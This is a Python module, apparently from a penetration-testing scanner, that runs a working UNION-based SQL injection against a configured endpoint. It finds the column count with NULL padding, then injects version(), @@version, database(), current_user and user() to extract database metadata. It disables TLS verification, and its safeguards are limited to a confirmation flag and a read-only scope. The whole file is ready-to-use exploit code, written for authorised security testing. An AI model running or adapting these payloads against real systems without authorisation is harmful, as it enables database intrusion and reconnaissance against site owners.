#!/usr/bin/env python3
"""sqli_extract.py - prove SQLi by extracting DB metadata, not just errors.

Read-only extraction of version/user/database via UNION. No table dumps and no
user rows.

Config (--sqli sqli.json):

{
  "confirm": true,
  "endpoint": "/rest/products/search",
  "param": "q",
  "method": "GET",
  "transport": "query",
  "quote": "'",
  "comment": "-- -",
  "max_columns": 8
}
"""
import json
import re
from typing import List
from urllib.parse import quote as urlquote, urljoin

import requests

try:
    from modules.injection import SQLI_ERROR_PATTERNS
    from modules._differential import probe_reachable, unreachable_report
except ImportError:  # direct execution from modules/
    from injection import SQLI_ERROR_PATTERNS
    from _differential import probe_reachable, unreachable_report

requests.packages.urllib3.disable_warnings()
FINDINGS = []
_SEEN = set()
VERSION_RE = re.compile(r"\b\d+\.\d+(?:\.\d+)?(?:[-+~][\w.]+)?\b")


def finding(severity, title, url, detail="", evidence="", confidence="confirmed"):
    key = (title, url)
    if key in _SEEN:
        return None
    _SEEN.add(key)
    f = {"module": "sqli_extract", "severity": severity, "title": title,
         "url": url, "detail": detail, "evidence": (evidence or "")[:400],
         "confidence": confidence}
    FINDINGS.append(f)
    print(f"\033[1;31m[{severity}]\033[0m {title} :: {detail}", flush=True)
    return f


def _send(session, endpoint, method, transport, param, value):
    if method == "GET":
        sep = "&" if "?" in endpoint else "?"
        return session.get(f"{endpoint}{sep}{param}={urlquote(value, safe='%')}",
                           timeout=15, verify=False)
    if transport == "json":
        return session.request(method, endpoint, json={param: value},
                               timeout=15, verify=False)
    return session.request(method, endpoint, data={param: value},
                           timeout=15, verify=False)


def _error(resp):
    if resp is None:
        return False
    if resp.status_code >= 500:
        return True
    return any(re.search(p, resp.text or "", re.I) for p in SQLI_ERROR_PATTERNS)


def _extract(base, cfg, session):
    endpoint = cfg.get("endpoint") or "/"
    endpoint = endpoint if str(endpoint).startswith(("http://", "https://")) else urljoin(base, endpoint)
    param = cfg.get("param") or "q"
    method = str(cfg.get("method") or "GET").upper()
    transport = str(cfg.get("transport") or "query").lower()
    q = cfg.get("quote") or "'"
    comment = cfg.get("comment") or "-- -"
    max_columns = int(cfg.get("max_columns", 8))

    baseline = _send(session, endpoint, method, transport, param, "test")
    if baseline is None or _error(baseline):
        print("[skip] sqli_extract: baseline is an error", flush=True)
        return
    base_text = baseline.text or ""

    columns = None
    for n in range(1, max_columns + 1):
        payload = f"test{q} UNION SELECT {','.join(['NULL'] * n)}{comment}"
        r = _send(session, endpoint, method, transport, param, payload)
        if r is not None and not _error(r) and (r.text or "") != base_text:
            columns = n
            break
    if columns is None:
        print("[skip] sqli_extract: UNION column count not confirmed", flush=True)
        return
    print(f"[*] sqli_extract: {columns} columns", flush=True)

    expressions = ["version()", "sqlite_version()", "@@version",
                   "database()", "current_user", "user()"]
    for expr in expressions:
        for pos in range(columns):
            vals = ["NULL"] * columns
            vals[pos] = expr
            payload = f"test{q} UNION SELECT {','.join(vals)}{comment}"
            r = _send(session, endpoint, method, transport, param, payload)
            if r is None or _error(r):
                continue
            text = r.text or ""
            m = VERSION_RE.search(text)
            if m and m.group(0) not in base_text:
                finding("CRITICAL", f"SQLi data extraction: {expr}", endpoint,
                        f"extracted value: {m.group(0)}",
                        f"payload={payload}\n{text[:300]}")
                return


def run(targets: List[str], sqli: str = None, auth_token: str = None):
    if not sqli:
        print("[SKIP] sqli_extract: no --sqli config", flush=True)
        return []
    try:
        cfg = json.load(open(sqli))
    except Exception as e:  # noqa: BLE001
        print(f"[ERROR] sqli_extract: cannot read config: {e}", flush=True)
        return []
    if cfg.get("confirm") is not True:
        print("[REFUSE] sqli_extract: confirm is not true", flush=True)
        return []
    session = requests.Session()
    session.headers.update({"User-Agent": "Mozilla/5.0 (Pentest; RedTeam/1.0)"})
    if auth_token:
        session.headers["Authorization"] = f"Bearer {auth_token}"
    for base in targets:
        ok, why = probe_reachable(session, base)
        if not ok:
            unreachable_report(__name__, base, why)
            continue
        _extract(base, cfg, session)
    return FINDINGS


if __name__ == "__main__":
    import sys
    print(run(sys.argv[1:]))
